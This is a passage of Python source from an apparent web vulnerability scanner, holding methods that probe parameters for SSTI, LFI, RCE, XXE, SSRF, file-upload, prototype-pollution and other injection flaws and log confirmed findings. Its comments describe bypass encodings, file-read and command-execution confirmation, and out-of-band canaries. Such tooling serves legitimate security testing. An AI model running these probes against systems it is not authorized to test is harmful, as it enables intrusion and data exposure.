        Builds an inject(value) closure and runs probe -> try each engine's
        arithmetic syntax -> confirm the engine COMPUTED 49163*49163 (then split
        Jinja2 vs Twig), falling back to a baseline-gated engine-error signal.
        Records the finding (technique sub-type + engine + learning_db evidence)
        and returns True on confirm; otherwise False and the caller falls back to
        the legacy SSTI path.
        """
        base_url = endpoint['url']
        param_name = param['name']
        method = endpoint.get('method', 'GET')
        if self._is_circuit_broken(base_url, param_name):
            return False

        # Keep non-200 bodies — a broken-template probe may surface the engine
        # error on a 500 (the engine-error fallback lives there).
        inject, last = self._make_inject(endpoint, param, keep_non_200=True)

        original_value = effective_param_value(param, '') or ''
        finding = probe_and_confirm_ssti(inject, original_value=original_value,
                                         baseline_text=baseline_text)
        if not finding:
            return False

        resp = last.get('response')
        status = resp.status_code if resp is not None else 200
        length = len(resp.content) if resp is not None else 0

        self.performance_monitor.increment_vulnerabilities()
        self.results['vulnerability_test_results'].append({
            'endpoint': base_url, 'parameter': param_name, 'vulnerability_type': 'ssti',
            'payload': finding.payload, 'context': finding.technique.value,
            'evidence': finding.evidence, 'engine': finding.engine, 'bypass_used': None,
            'response_status': status, 'response_length': length,
            'timestamp': time.strftime('%H:%M:%S'), 'confidence': finding.confidence,
        })
        try:
            self.vuln_logger.log_vulnerability(
                endpoint=base_url, parameter=param_name, payload=finding.payload,
                vulnerability_type='ssti', bypass_used=None, response_status=status,
                response_length=length, method=method,
                headers=dict(resp.request.headers) if resp is not None else {},
                confidence=finding.confidence, context=finding.technique.value,
                evidence=finding.evidence, verification_status_override='confirmed',
                param_location=param.get('location'),
                path_index=param.get('path_index'),
            )
        except Exception as e:
            logger.debug(f"ssti_context log error: {e}")

        ctx = f"Technique:  {finding.technique.value}"
        if finding.engine:
            ctx += f" (engine: {finding.engine})"
        self._print_vuln_box('ssti', base_url, param_name, method, finding.payload,
                             status, length, finding.confidence,
                             extra_lines=[f"{ctx} — {finding.evidence}"],
                             param_location=param.get('location'),
                             path_index=param.get('path_index'))

        _ldb = getattr(self, 'learning_db', None)
        _sid = getattr(self, 'scan_id', None)
        if _ldb and _sid is not None:
            try:
                conf = max(1, min(99, int(finding.confidence)))
                _ldb.record_evidence_weight(
                    scan_id=_sid, evidence_type=f'ssti.{finding.technique.value}',
                    tool='crawler', lr=conf / (100 - conf), true_positive=True,
                    context=finding.technique.value,
                )
            except Exception as e:
                logger.debug(f"ssti_context learning_db record failed: {e}")
        return True

    def _lfi_context_scan(self, endpoint, param, baseline_text=None):
        """Technique-aware LFI detection for one parameter (see lfi_context).

        Builds an inject(value) closure and runs probe -> try php://filter source
        disclosure / traversal file reads -> confirm the SERVER returned real
        file content (reflection-stripped, baseline-gated). Records the finding
        (technique + target file + learning_db evidence) and returns True on
        confirm; otherwise False and the caller falls back to the legacy LFI path.
        """
        base_url = endpoint['url']
        param_name = param['name']
        method = endpoint.get('method', 'GET')
        if self._is_circuit_broken(base_url, param_name):
            return False

        # Keep non-200 bodies — file content is sometimes served under a non-200
        # (e.g. a 500 page that still echoes the included file). preserve_encoding
        # so the %2f / %c0%af / double-encoded bypass payloads reach the server
        # intact instead of being double-encoded into literal text.
        inject, last = self._make_inject(endpoint, param, keep_non_200=True,
                                         preserve_encoding=True)

        original_value = effective_param_value(param, '') or ''
        finding = probe_and_confirm_lfi(inject, original_value=original_value,
                                        baseline_text=baseline_text)
        if not finding:
            return False

        resp = last.get('response')
        status = resp.status_code if resp is not None else 200
        length = len(resp.content) if resp is not None else 0

        self.performance_monitor.increment_vulnerabilities()
        self.results['vulnerability_test_results'].append({
            'endpoint': base_url, 'parameter': param_name, 'vulnerability_type': 'lfi',
            'payload': finding.payload, 'context': finding.technique.value,
            'evidence': finding.evidence, 'target_file': finding.target_file,
            'bypass_used': None, 'response_status': status, 'response_length': length,
            'timestamp': time.strftime('%H:%M:%S'), 'confidence': finding.confidence,
        })
        try:
            self.vuln_logger.log_vulnerability(
                endpoint=base_url, parameter=param_name, payload=finding.payload,
                vulnerability_type='lfi', bypass_used=None, response_status=status,
                response_length=length, method=method,
                headers=dict(resp.request.headers) if resp is not None else {},
                confidence=finding.confidence, context=finding.technique.value,
                evidence=finding.evidence, verification_status_override='confirmed',
                param_location=param.get('location'),
                path_index=param.get('path_index'),
            )
        except Exception as e:
            logger.debug(f"lfi_context log error: {e}")

        ctx = f"Technique:  {finding.technique.value}"
        if finding.target_file:
            ctx += f" ({finding.target_file})"
        self._print_vuln_box('lfi', base_url, param_name, method, finding.payload,
                             status, length, finding.confidence,
                             extra_lines=[f"{ctx} — {finding.evidence}"],
                             param_location=param.get('location'),
                             path_index=param.get('path_index'))

        _ldb = getattr(self, 'learning_db', None)
        _sid = getattr(self, 'scan_id', None)
        if _ldb and _sid is not None:
            try:
                conf = max(1, min(99, int(finding.confidence)))
                _ldb.record_evidence_weight(
                    scan_id=_sid, evidence_type=f'lfi.{finding.technique.value}',
                    tool='crawler', lr=conf / (100 - conf), true_positive=True,
                    context=finding.technique.value,
                )
            except Exception as e:
                logger.debug(f"lfi_context learning_db record failed: {e}")
        return True

    def _rce_context_scan(self, endpoint, param, baseline_text=None):
        """Technique-aware RCE detection for one parameter (see rce_context).

        Builds an inject(value) closure and runs probe -> inject OS commands ->
        confirm the SHELL executed (a marker-wrapped computed product, or real
        `id` output), reflection-stripped and baseline-gated. Records the finding
        and returns True on confirm; otherwise False and the caller falls back to
        the legacy RCE path (which owns the time-based blind detection)."""
        base_url = endpoint['url']
        param_name = param['name']
        method = endpoint.get('method', 'GET')
        if self._is_circuit_broken(base_url, param_name):
            return False

        # preserve_encoding so RCE payloads carrying %0a (newline injection) and
        # other percent-escapes are not double-encoded on the wire.
        inject, last = self._make_inject(endpoint, param, keep_non_200=True,
                                         preserve_encoding=True)

        original_value = effective_param_value(param, '') or ''
        finding = probe_and_confirm_rce(inject, original_value=original_value,
                                        baseline_text=baseline_text)
        if not finding:
            return False

        resp = last.get('response')
        status = resp.status_code if resp is not None else 200
        length = len(resp.content) if resp is not None else 0

        self.performance_monitor.increment_vulnerabilities()
        self.results['vulnerability_test_results'].append({
            'endpoint': base_url, 'parameter': param_name, 'vulnerability_type': 'rce',
            'payload': finding.payload, 'context': finding.technique.value,
            'evidence': finding.evidence, 'bypass_used': None,
            'response_status': status, 'response_length': length,
            'timestamp': time.strftime('%H:%M:%S'), 'confidence': finding.confidence,
        })
        try:
            self.vuln_logger.log_vulnerability(
                endpoint=base_url, parameter=param_name, payload=finding.payload,
                vulnerability_type='rce', bypass_used=None, response_status=status,
                response_length=length, method=method,
                headers=dict(resp.request.headers) if resp is not None else {},
                confidence=finding.confidence, context=finding.technique.value,
                evidence=finding.evidence, verification_status_override='confirmed',
                param_location=param.get('location'),
                path_index=param.get('path_index'),
            )
        except Exception as e:
            logger.debug(f"rce_context log error: {e}")

        self._print_vuln_box('rce', base_url, param_name, method, finding.payload,
                             status, length, finding.confidence,
                             extra_lines=[f"Technique:  {finding.technique.value} — {finding.evidence}"],
                             param_location=param.get('location'),
                             path_index=param.get('path_index'))

        _ldb = getattr(self, 'learning_db', None)
        _sid = getattr(self, 'scan_id', None)
        if _ldb and _sid is not None:
            try:
                conf = max(1, min(99, int(finding.confidence)))
                _ldb.record_evidence_weight(
                    scan_id=_sid, evidence_type=f'rce.{finding.technique.value}',
                    tool='crawler', lr=conf / (100 - conf), true_positive=True,
                    context=finding.technique.value,
                )
            except Exception as e:
                logger.debug(f"rce_context learning_db record failed: {e}")
        return True

    def _record_context_finding(self, vuln_type, endpoint, param, finding, resp):
        """Shared recorder for the response-aware engines (open-redirect, CRLF).

        Mirrors the body-engine scans: appends to results, logs, prints the box,
        and records a learning_db evidence weight. ``finding`` exposes
        ``technique`` (Enum), ``payload``, ``confidence``, ``evidence``."""
        base_url = endpoint['url']
        param_name = param['name']
        method = endpoint.get('method', 'GET')
        status = getattr(resp, 'status_code', 200) if resp is not None else 200
        try:
            length = len(resp.content) if resp is not None else 0
        except Exception:
            length = 0
        tech = finding.technique.value

        self.performance_monitor.increment_vulnerabilities()
        self.results['vulnerability_test_results'].append({
            'endpoint': base_url, 'parameter': param_name, 'vulnerability_type': vuln_type,
            'payload': finding.payload, 'context': tech, 'evidence': finding.evidence,
            'bypass_used': None, 'response_status': status, 'response_length': length,
            'timestamp': time.strftime('%H:%M:%S'), 'confidence': finding.confidence,
        })
        try:
            req_headers = dict(resp.request.headers) if resp is not None and getattr(
                resp, 'request', None) is not None else {}
            self.vuln_logger.log_vulnerability(
                endpoint=base_url, parameter=param_name, payload=finding.payload,
                vulnerability_type=vuln_type, bypass_used=None, response_status=status,
                response_length=length, method=method, headers=req_headers,
                confidence=finding.confidence, context=tech,
                evidence=finding.evidence, verification_status_override='confirmed',
                param_location=param.get('location'),
                path_index=param.get('path_index'),
            )
        except Exception as e:
            logger.debug(f"{vuln_type}_context log error: {e}")

        self._print_vuln_box(vuln_type, base_url, param_name, method, finding.payload,
                             status, length, finding.confidence,
                             extra_lines=[f"Technique:  {tech} — {finding.evidence}"],
                             verification_status_override='confirmed',
                             evidence=finding.evidence,
                             param_location=param.get('location'),
                             path_index=param.get('path_index'))

        _ldb = getattr(self, 'learning_db', None)
        _sid = getattr(self, 'scan_id', None)
        if _ldb and _sid is not None:
            try:
                conf = max(1, min(99, int(finding.confidence)))
                _ldb.record_evidence_weight(
                    scan_id=_sid, evidence_type=f'{vuln_type}.{tech}', tool='crawler',
                    lr=conf / (100 - conf), true_positive=True, context=tech,
                )
            except Exception as e:
                logger.debug(f"{vuln_type}_context learning_db record failed: {e}")

    def _open_redirect_context_scan(self, endpoint, param, baseline_text=None):
        """Structural open-redirect detection: confirm a redirect to our canary
        host (3xx Location / meta-refresh / JS). Uses a non-following send so the
        3xx is observable. Returns True on confirm, else False (legacy fallback)."""
        base_url = endpoint['url']
        param_name = param['name']
        if self._is_circuit_broken(base_url, param_name):
            return False
        send = self._make_send(endpoint, param, allow_redirects=False)
        finding = probe_and_confirm_open_redirect(
            send, original_value=effective_param_value(param, '') or '')
        if not finding:
            return False
        # Re-send the confirming payload once to capture the response for metadata.
        resp = send(finding.payload)
        self._record_context_finding('open_redirect', endpoint, param, finding, resp)
        return True

    def _crlf_context_scan(self, endpoint, param, baseline_text=None):
        """Structural CRLF detection: confirm an injected marker header/cookie in
        the response headers. Returns True on confirm, else False (legacy fallback)."""
        base_url = endpoint['url']
        param_name = param['name']
        if self._is_circuit_broken(base_url, param_name):
            return False
        send = self._make_send(endpoint, param, allow_redirects=False, preserve_encoding=True)
        finding = probe_and_confirm_crlf(
            send, original_value=effective_param_value(param, '') or '')
        if not finding:
            return False
        resp = send(finding.payload)
        self._record_context_finding('crlf', endpoint, param, finding, resp)
        return True

    def _xpath_context_scan(self, endpoint, param, baseline_text=None):
        """Technique-aware XPath detection: error-based + boolean oracle
        (TRUE==baseline / FALSE diverges). Returns True on confirm, else False
        (legacy fallback)."""
        base_url = endpoint['url']
        param_name = param['name']
        if self._is_circuit_broken(base_url, param_name):
            return False
        inject, last = self._make_inject(endpoint, param, keep_non_200=True)
        finding = probe_and_confirm_xpath(
            inject, original_value=effective_param_value(param, '1') or '1',
            baseline_text=baseline_text)
        if not finding:
            return False
        self._record_context_finding('xpath', endpoint, param, finding, last.get('response'))
        return True

    def _nosqli_context_scan(self, endpoint, param, baseline_text=None):
        """Technique-aware NoSQL detection: error-based + string/$where boolean
        oracle. Returns True on confirm, else False (legacy fallback)."""
        base_url = endpoint['url']
        param_name = param['name']
        if self._is_circuit_broken(base_url, param_name):
            return False
        inject, last = self._make_inject(endpoint, param, keep_non_200=True)
        finding = probe_and_confirm_nosqli(
            inject, original_value=effective_param_value(param, '1') or '1',
            baseline_text=baseline_text)
        if not finding:
            return False
        self._record_context_finding('nosqli', endpoint, param, finding, last.get('response'))
        return True

    def _ldapi_context_scan(self, endpoint, param, baseline_text=None):
        """Technique-aware LDAP detection: error + boolean oracle + auth-bypass
        (auth-specific markers only). Returns True on confirm, else False."""
        base_url = endpoint['url']
        param_name = param['name']
        if self._is_circuit_broken(base_url, param_name):
            return False
        inject, last = self._make_inject(endpoint, param, keep_non_200=True)
        finding = probe_and_confirm_ldapi(
            inject, original_value=effective_param_value(param, '1') or '1',
            baseline_text=baseline_text)
        if not finding:
            return False
        self._record_context_finding('ldapi', endpoint, param, finding, last.get('response'))
        return True

    def _ssrf_context_scan(self, endpoint, param, baseline_text=None):
        """In-band SSRF detection: confirm internal/cloud-metadata content in the
        response (the OOB path owns blind SSRF). Returns True on confirm, else
        False (legacy + OOB still run)."""
        base_url = endpoint['url']
        param_name = param['name']
        if self._is_circuit_broken(base_url, param_name):
            return False
        inject, last = self._make_inject(endpoint, param, keep_non_200=True)
        finding = probe_and_confirm_ssrf(
            inject, original_value=effective_param_value(param, '') or '',
            baseline_text=baseline_text)
        if not finding:
            return False
        self._record_context_finding('ssrf', endpoint, param, finding, last.get('response'))
        return True

    def _file_upload_stack_hint(self):
        """Guess a server-side execution family from fingerprinted technologies.
        Falls back to ``php`` which is the most common on amateur stacks."""
        techs = ' '.join(str(t).lower() for t in (self.results.get('technologies') or []))
        if any(k in techs for k in ('asp.net', 'iis', 'aspx')):
            return 'asp'
        if any(k in techs for k in ('tomcat', 'jboss', 'jsp', 'java')):
            return 'jsp'
        if any(k in techs for k in ('nginx', 'apache', 'php', 'wordpress', 'drupal', 'joomla')):
            return 'php'
        return 'php'

    def _file_upload_stored_url(self, action_url, response, filename):
        """Try to recover the URL the server stored the upload at.

        Looks at Location: header, then at the response body for a path/URL that
        ends with ``filename``. Returns an absolute URL or None. When None, the
        driver drops to ACCEPTED-tier only (no EXECUTE/STORED/RACE)."""
        if response is None:
            return None
        loc = response.headers.get('Location') if hasattr(response, 'headers') else None
        if loc:
            return urllib.parse.urljoin(action_url, loc)
        body = getattr(response, 'text', '') or ''
        stem = re.escape(filename.split('/')[-1])
        m = re.search(rf"(https?://[\w\-./%]+/{stem}|/[\w\-./%]+/{stem})", body)
        if m:
            return urllib.parse.urljoin(action_url, m.group(1))
        return None

    def _file_upload_context_scan(self, endpoint, param):
        """Technique-aware file-upload detection for one multipart form input.

        Builds an ``upload(filename, content, content_type)`` closure around the
        form action, plus a ``fetch(url)`` closure that reuses the scan session
        so cookies/auth propagate. Wires the interactsh token when available so
        the SVG-XXE-OOB tier can fire via the normal ``_finalize_oob`` flow.
        """
        base_url = endpoint['url']
        param_name = param['name']
        method = endpoint.get('method', 'POST')
        if self._is_circuit_broken(base_url, param_name):
            return False

        other_fields = {
            p['name']: effective_param_value(p, '')
            for p in endpoint.get('parameters', [])
            if p.get('name') and p.get('name') != param_name and p.get('type') != 'file'
        }

        last_upload = {'response': None}

        def _upload(filename, content, content_type):
            try:
                if self.rate_limiter:
                    self.rate_limiter.wait()
                files = {param_name: (filename, content, content_type or 'application/octet-stream')}
                resp = self.session.request(
                    method.upper(), base_url, files=files, data=other_fields,
                    timeout=self.http_timeout, verify=_VERIFY_TLS,
                    allow_redirects=True,
                )
            except Exception as e:
                logger.debug(f"file_upload send error ({filename!r}): {e}")
                return None
            last_upload['response'] = resp
            stored = self._file_upload_stored_url(base_url, resp, filename)
            return _UploadResponse(
                status=resp.status_code,
                body=resp.text or '',
                headers=dict(resp.headers),
                stored_url=stored,
            )

        def _fetch(url):
            try:
                if self.rate_limiter:
                    self.rate_limiter.wait()
                r = self.session.get(url, timeout=self.http_timeout,
                                     verify=_VERIFY_TLS, allow_redirects=True)
            except Exception as e:
                logger.debug(f"file_upload fetch error ({url!r}): {e}")
                return None
            return _FetchResponse(
                status=r.status_code, body=r.text or '',
                content_type=r.headers.get('Content-Type', ''),
            )

        # Interactsh wiring for SVG-XXE-OOB. The callback arrives post-scan via
        # _finalize_oob, so oob_hit always says 'no' at probe time; the token is
        # still registered so the async callback is correlated to this endpoint.
        oob_host, oob_token = None, None
        domain = self._ensure_oob()
        if domain:
            oob_token = secrets.token_hex(5)
            oob_host = f"{oob_token}.{domain}"
            self._oob_canaries[oob_token] = {
                'endpoint': base_url, 'param': param_name,
                'vuln_type': 'file_upload',
            }

        stem = re.sub(r'\W+', '', param_name)[:16] or 'shell'
        finding = probe_and_confirm_upload(
            _upload,
            stem=stem,
            stack_hint=self._file_upload_stack_hint(),
            fetch=_fetch,
            oob_host=oob_host,
            oob_token=oob_token,
            oob_hit=(lambda _t: False),  # resolved asynchronously in _finalize_oob
        )
        if not finding:
            return False

        resp = last_upload['response']
        status = getattr(resp, 'status_code', 200) if resp is not None else 200
        try:
            length = len(resp.content) if resp is not None else 0
        except Exception:
            length = 0
        tech = finding.technique.value
        conf_tier = finding.confirmation.value

        self.performance_monitor.increment_vulnerabilities()
        self.results['vulnerability_test_results'].append({
            'endpoint': base_url, 'parameter': param_name,
            'vulnerability_type': 'file_upload',
            'payload': finding.filename, 'context': f"{tech}/{conf_tier}",
            'evidence': finding.evidence, 'bypass_used': None,
            'response_status': status, 'response_length': length,
            'timestamp': time.strftime('%H:%M:%S'),
            'confidence': finding.confidence,
            'stored_url': finding.stored_url,
        })
        try:
            req_headers = dict(resp.request.headers) if resp is not None and getattr(
                resp, 'request', None) is not None else {}
            self.vuln_logger.log_vulnerability(
                endpoint=base_url, parameter=param_name,
                payload=f"{finding.filename} ({finding.content_type})",
                vulnerability_type='file_upload', bypass_used=None,
                response_status=status, response_length=length, method=method,
                headers=req_headers, confidence=finding.confidence,
                context=f"{tech}/{conf_tier}", evidence=finding.evidence,
                verification_status_override='confirmed',
                param_location=param.get('location'),
                path_index=param.get('path_index'),
            )
        except Exception as e:
            logger.debug(f"file_upload_context log error: {e}")

        extra = [f"Technique:  {tech} / {conf_tier} — {finding.evidence}"]
        if finding.stored_url:
            extra.append(f"Stored at:  {finding.stored_url}")
        self._print_vuln_box('file_upload', base_url, param_name, method,
                             finding.filename, status, length,
                             finding.confidence, extra_lines=extra,
                             param_location=param.get('location'),
                             path_index=param.get('path_index'))

        _ldb = getattr(self, 'learning_db', None)
        _sid = getattr(self, 'scan_id', None)
        if _ldb and _sid is not None:
            try:
                conf = max(1, min(99, int(finding.confidence)))
                _ldb.record_evidence_weight(
                    scan_id=_sid,
                    evidence_type=f'file_upload.{tech}.{conf_tier}',
                    tool='crawler', lr=conf / (100 - conf),
                    true_positive=True, context=tech,
                )
            except Exception as e:
                logger.debug(f"file_upload_context learning_db record failed: {e}")
        return True

    def _xxe_context_scan(self, endpoint, param, baseline_text=None):
        """Technique-aware XXE detection against an XML-parsing endpoint.

        The inject() boundary here is the WHOLE request body: each payload is
        a full XML document sent with Content-Type: application/xml. That
        matches the common XXE sinks (SOAP/REST-XML/SAML/file-converter)
        where the server parses the request body as XML regardless of the
        form-field layout. The XInclude variant covers parsers that disable
        DTD but leave XInclude on; the error-based variant leaks the file
        content through a parser error; BLIND_OOB wires through interactsh
        the same way file_upload's SVG-XXE does.
        """
        base_url = endpoint['url']
        param_name = param.get('name', '<body>')
        method = (endpoint.get('method') or 'POST').upper()
        if self._is_circuit_broken(base_url, param_name):
            return False

        last_resp = {'resp': None}

        def _inject(xml_body):
            try:
                if self.rate_limiter:
                    self.rate_limiter.wait()
                r = self.session.request(
                    method if method in ('POST', 'PUT') else 'POST',
                    base_url, data=xml_body,
                    headers={'Content-Type': 'application/xml',
                             'Accept': 'application/xml, text/xml, */*'},
                    timeout=self.http_timeout, verify=_VERIFY_TLS,
                    allow_redirects=True,
                )
            except Exception as e:
                logger.debug(f"xxe inject error: {e}")
                return None
            last_resp['resp'] = r
            return r.text or ''

        # Interactsh wiring for BLIND_OOB (correlated post-scan via
        # _finalize_oob; oob_hit returns False at probe time).
        oob_host, oob_token = None, None
        domain = self._ensure_oob()
        if domain:
            oob_token = secrets.token_hex(5)
            oob_host = f"{oob_token}.{domain}"
            self._oob_canaries[oob_token] = {
                'endpoint': base_url, 'param': param_name, 'vuln_type': 'xxe',
            }

        finding = probe_and_confirm_xxe(
            _inject, baseline_text=baseline_text,
            oob_host=oob_host, oob_token=oob_token,
            oob_hit=(lambda _t: False),
        )
        if not finding:
            return False

        resp = last_resp['resp']
        self._record_context_finding('xxe', endpoint, param, finding, resp)
        return True

    class _IDORFindingAdapter:
        """Thin adapter so an IDORFinding (tried_id) can flow through
        :meth:`_record_context_finding` which expects a ``payload`` attribute,
        the shape SQLi/XSS/SSTI findings already carry."""
        def __init__(self, finding):
            self.technique = finding.technique
            self.payload = finding.tried_id
            self.confidence = finding.confidence
            self.evidence = finding.evidence

    class _HPPFindingAdapter:
        """Adapter: HPPFinding carries marker_a/marker_b instead of 'payload'."""
        def __init__(self, finding):
            self.technique = finding.technique
            self.payload = f"{finding.marker_a}&{finding.marker_b}"
            self.confidence = finding.confidence
            self.evidence = finding.evidence

    def _hpp_context_scan_once(self, endpoint, param):
        """Run the HPP precedence fingerprint ONCE per (endpoint, parameter).

        Builds a pollute(v1, v2) closure that sends the parameter duplicated
        (``?p=v1&p=v2`` on GET, the body equivalent on POST) and a canonical(v)
        closure that sends the single-value reference, so the module's
        GATEWAY_DRIFT tier can look for parser disagreement between layers.
        """
        base_url = endpoint['url']
        param_name = param['name']
        if not param_name:
            return
        # HPP is a query/body-pollution technique: path segments cannot be
        # duplicated (``/g/1/g/2`` is not the same key twice, it is two
        # different segments). Skip path-segment params instead of building
        # a meaningless ``?path_id_1=v1&path_id_1=v2`` request the backend
        # ignores and that would feed the verifier a constant response.
        if param.get('location') == 'path':
            return
        # Deduplicate per (endpoint, parameter) across the whole scan.
        if not hasattr(self, '_hpp_fingerprinted'):
            self._hpp_fingerprinted = set()
        key = (base_url, param_name)
        if key in self._hpp_fingerprinted:
            return
        self._hpp_fingerprinted.add(key)

        if self._is_circuit_broken(base_url, param_name):
            return

        method = (endpoint.get('method') or 'GET').upper()
        ctype = (endpoint.get('content_type') or '').lower()
        is_json = endpoint.get('body_type') == 'json' or 'application/json' in ctype

        def _siblings():
            return [(p.get('name', ''), effective_param_value(p, ''))
                    for p in endpoint.get('parameters', [])
                    if p.get('name') and p.get('name') != param_name]

        def _send(pairs):
            """Send one request with the given (name, value) pairs for the
            TARGET parameter, preserving siblings. Returns response body."""
            try:
                if self.rate_limiter:
                    self.rate_limiter.wait()
                if method == 'GET':
                    sep = '&' if '?' in base_url else '?'
                    qs = '&'.join(f"{urllib.parse.quote(n)}={urllib.parse.quote(v)}"
                                  for n, v in pairs)
                    for sn, sv in _siblings():
                        qs += f"&{urllib.parse.quote(sn)}={urllib.parse.quote(sv)}"
                    r = self.session.get(f"{base_url}{sep}{qs}",
                                         timeout=self.http_timeout,
                                         verify=_VERIFY_TLS, allow_redirects=True)
                elif is_json:
                    # JSON cannot represent duplicate keys cleanly; fall back
                    # to form-urlencoded with duplicate param names, which is
                    # what JSON-tolerant backends often accept too.
                    body = '&'.join(f"{urllib.parse.quote(n)}={urllib.parse.quote(v)}"
                                    for n, v in pairs)
                    for sn, sv in _siblings():
                        body += f"&{urllib.parse.quote(sn)}={urllib.parse.quote(sv)}"
                    r = self.session.post(base_url, data=body,
                                          headers={'Content-Type': 'application/x-www-form-urlencoded'},
                                          timeout=self.http_timeout,
                                          verify=_VERIFY_TLS, allow_redirects=True)
                else:
                    body = '&'.join(f"{urllib.parse.quote(n)}={urllib.parse.quote(v)}"
                                    for n, v in pairs)
                    for sn, sv in _siblings():
                        body += f"&{urllib.parse.quote(sn)}={urllib.parse.quote(sv)}"
                    r = self.session.post(base_url, data=body,
                                          headers={'Content-Type': 'application/x-www-form-urlencoded'},
                                          timeout=self.http_timeout,
                                          verify=_VERIFY_TLS, allow_redirects=True)
                return r.text or ''
            except Exception as e:
                logger.debug(f"hpp send error: {e}")
                return None

        def pollute(v1, v2):
            return _send([(param_name, v1), (param_name, v2)])

        def canonical(v):
            return _send([(param_name, v)])

        finding = probe_and_confirm_hpp(pollute, canonical=canonical)
        if not finding:
            return

        # PR #176 — only the GATEWAY_DRIFT tier produces a vulnerability
        # finding. PRECEDENCE_FINGERPRINT is parser intel (hpp_context.py:172
        # "precedence fingerprint alone is intel, not exploit"): it just
        # reports which duplicate-param rule the server follows, without
        # proving any layer disagrees. Live vidaxl scan emitted 583 of these
        # as vulns, drowning real findings in noise. Keep them as a DEBUG
        # log line for the learning DB / intel path, and return without
        # recording as a vulnerability.
        if finding.technique != HPPTechnique.GATEWAY_DRIFT:
            logger.debug(
                f"HPP precedence intel on {base_url} param={param_name!r}: "
                f"{finding.evidence} (not recorded as vuln)"
            )
            return

        # Record as a context finding. There is no response object with a
        # .status_code / .content here (we discarded them for simplicity;
        # the body-shape data is what matters for HPP), so pass None.
        self._record_context_finding('hpp', endpoint, param,
                                      self._HPPFindingAdapter(finding), None)

    _GRAPHQL_PATH_RE = re.compile(r"/(graphql|graphiql|graphql\.php|graphql/console|api/graphql|query)\b", re.I)

    class _GraphQLFindingAdapter:
        """GraphQLFinding payload is the actual probe body (JSON string), so
        it already has a .payload attribute; this adapter preserves it and
        normalises the technique label for _record_context_finding."""
        def __init__(self, finding):
            self.technique = finding.technique
            self.payload = finding.payload
            self.confidence = finding.confidence
            self.evidence = finding.evidence

    def _looks_like_graphql_url(self, url, response):
        """Return True when URL path or response body hints at a GraphQL
        endpoint. Fast reject (regex + substring) so the full probe only
        fires on real candidates."""
        if self._GRAPHQL_PATH_RE.search(url or ''):
            return True
        if response is None:
            return False
        body = getattr(response, 'text', '') or ''
        if '"__typename"' in body or '"__schema"' in body:
            return True
        return False

    def _graphql_context_scan_once(self, url, response):
        """Probe a candidate GraphQL endpoint for misconfigurations.

        Fires ``probe_and_confirm_graphql`` against the URL with
        ``Content-Type: application/json``. Confirmed findings are recorded
        individually (introspection / field-suggestions / batching / alias /
        endpoint-exposed can all co-exist on the same target)."""
        if not self._looks_like_graphql_url(url, response):
            return
        if not hasattr(self, '_graphql_probed'):
            self._graphql_probed = set()
        canonical_url = self.normalize_url(url) or url
        if canonical_url in self._graphql_probed:
            return
        self._graphql_probed.add(canonical_url)

        last_resp = {'resp': None}

        def send(body):
            try:
                if self.rate_limiter:
                    self.rate_limiter.wait()
                r = self.session.post(
                    canonical_url, data=body,
                    headers={'Content-Type': 'application/json',
                             'Accept': 'application/json, */*'},
                    timeout=self.http_timeout, verify=_VERIFY_TLS,
                    allow_redirects=True,
                )
            except Exception as e:
                logger.debug(f"graphql probe error on {canonical_url}: {e}")
                return None
            last_resp['resp'] = r
            return _GraphQLResponseView(status=r.status_code, body=r.text or '')

        findings = probe_and_confirm_graphql(send)
        if not findings:
            return

        # Synthesise a lightweight endpoint/param shape so _record_context_finding
        # has what it needs. GraphQL is service-level: there is no "parameter",
        # and the finding carries the probe body as its payload already.
        endpoint = {'url': canonical_url, 'method': 'POST'}
        param = {'name': '<body>'}
        resp = last_resp['resp']
        for finding in findings:
            self._record_context_finding('graphql', endpoint, param,
                                          self._GraphQLFindingAdapter(finding), resp)

    class _PPFindingAdapter:
        """Adapter: PPFinding carries technique + polluted_key + marker; the
        shared recorder expects a ``payload`` attribute, so we synthesise it
        from the pollution key / marker pair."""
        def __init__(self, finding):
            self.technique = finding.technique
            self.payload = f"__proto__[{finding.polluted_key}]={finding.marker}"
            self.confidence = finding.confidence
            self.evidence = finding.evidence

    def _sspp_context_scan_once(self, url, response=None):
        """Probe a candidate Node.js endpoint for Server-Side Prototype Pollution.

        Dedup per endpoint URL. Gating: tech hint says Node.js/JS OR the
        current response's Content-Type is JSON (common signal of a Node
        backend). When called without a ``response`` (seeded endpoints
        or any caller without a prior GET), the Content-Type gate is
        bypassed and only the tech-hint gate remains — explicit intent
        (operator passed ``--prototype-pollution`` or seeded a URL
        list) is honoured over opportunistic gating. The pollute()
        closure sends the payload (JSON body for PROTO_JSON, query-
        string injection for the other techniques); the probe()
        closure sends a FOLLOW-UP clean GET to the SAME url in the
        SAME session so the pollution lands in the same worker
        (keep-alive).
        """
        if not hasattr(self, '_sspp_probed'):
            self._sspp_probed = set()
        canonical_url = self.normalize_url(url) or url
        if canonical_url in self._sspp_probed:
            return
        self._sspp_probed.add(canonical_url)

        # Gating — permissive: node-ish tech hint OR JSON response.
        # When ``response`` is None (seeded path), the Content-Type gate is
        # bypassed: the caller already expressed explicit intent to test
        # this URL. Only the tech-hint gate remains as an optional filter,
        # and the dispatch runs unconditionally when both signals are
        # missing (operator opted in via --prototype-pollution or seed).
        tech_hints = getattr(self, 'technology_hints', {}) or {}
        tech_lang = (tech_hints.get('language') or '').lower()
        tech_fw = (tech_hints.get('framework') or '').lower()
        is_nodeish = (
            tech_lang in ('nodejs', 'node', 'javascript', 'js')
            or any(fw in tech_fw for fw in ('express', 'fastify', 'koa', 'hapi', 'nest'))
        )
        ctype = ''
        if response is not None:
            try:
                ctype = (response.headers.get('Content-Type') or '').lower()
            except Exception:
                ctype = ''
        is_json_ct = 'application/json' in ctype
        # Skip the ctype-or-tech gate when the caller supplied no response:
        # that path (scan_seeded_endpoints and similar) is an explicit
        # opt-in. The probe is harmless (benign random markers) and the
        # dedup set prevents re-firing per endpoint.
        if response is not None and not (is_nodeish or is_json_ct):
            return

        if self._is_circuit_broken(canonical_url, '<body>'):
            return

        last_resp = {'resp': None}
        # Baseline body for the follow-up guard: if the baseline already
        # carries the random marker, something is deeply wrong (or a cache
        # is echoing stale test payloads) and we must not claim pollution.
        baseline_body = ''
        try:
            br = self.session.get(canonical_url, timeout=self.http_timeout,
                                  verify=_VERIFY_TLS, allow_redirects=True)
            baseline_body = br.text or ''
        except Exception as e:
            logger.debug(f"sspp baseline error on {canonical_url}: {e}")

        def _send_json(body):
            try:
                if self.rate_limiter:
                    self.rate_limiter.wait()
                r = self.session.post(
                    canonical_url, data=body,
                    headers={'Content-Type': 'application/json',
                             'Accept': 'application/json, */*'},
